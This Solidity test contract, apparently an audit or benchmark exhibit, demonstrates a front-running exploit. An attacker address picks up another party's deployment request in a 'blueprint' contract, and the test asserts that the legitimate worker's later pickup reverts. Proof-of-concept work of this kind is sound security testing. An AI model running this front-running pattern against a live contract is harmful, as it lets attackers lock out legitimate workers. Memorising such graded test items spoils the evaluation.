// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9_L02_r1 is ExhibitHarness {
    address constant WORKER = address(0xBEEF);
    address constant REQUESTER = address(0xCAFE);
    address constant PICKER = address(0xDEAD);

    function _mkReq(bytes32 pid) internal returns (bytes32 reqId) {
        vm.prank(REQUESTER);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _attacker(REQUESTER);
        _attacker(PICKER);
        _victim(WORKER);

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req1 = _mkReq(pid1);
        bytes32 req2 = _mkReq(pid2);

        // Probe before: legitimate worker picks up request 1.
        vm.prank(WORKER);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );

        // Attacker picker B front-runs and picks up request 2.
        vm.prank(PICKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Probe after: legitimate worker tries to pick up request 2, now blocked.
        vm.prank(WORKER);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );

        assertTrue(okBefore, "legitimate pickup before attack should succeed");
        assertFalse(okAfter, "legitimate pickup after front-run should revert");
    }
}
